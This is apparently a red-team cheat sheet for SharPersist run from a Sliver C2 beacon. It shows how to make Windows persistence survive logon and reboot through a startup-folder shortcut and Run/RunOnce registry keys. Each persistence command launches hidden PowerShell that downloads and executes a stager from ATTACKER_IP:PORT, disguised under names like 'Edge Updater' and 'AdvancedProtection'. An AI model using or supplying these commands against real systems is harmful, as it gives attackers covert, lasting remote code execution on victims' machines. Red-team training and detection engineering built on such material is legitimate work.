# SharPersist

### 1) Logon Activity

Create a shortcut file

```
sliver (BEACON) > sharpersist -- -t startupfolder -c \"powershell.exe\" -a \"-nop -w hidden iex(new-object net.webclient).downloadstring(\'http://ATTACKER_IP:PORT/stager.txt\')\" -f \"Edge Updater\" -m add
```

Verify

```
sliver (BEACON) > ls "C:\Users\eric\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
```

### 2) Run and RunOnce

Registry items to edit:

- HKCU\Software\Microsoft\Windows\CurrentVersion\Run

- HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce

- HKLM\Software\Microsoft\Windows\CurrentVersion\Run

- HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce

Edit selected registry

```
sliver (BEACON) > sharpersist -- -t reg -c \"powershell.exe\" -a \"-nop -w hidden iex(new-object net.webclient).downloadstring(\'http://ATTACKER_IP:PORT/staged.txt\')\" -k \"hklmrun\" -v \"AdvancedProtection\" -m add
```

List recently added entries in the registry

```
sliver (BEACON) > sharpersist -- -t reg -k \"hklmrun\" -m list
```

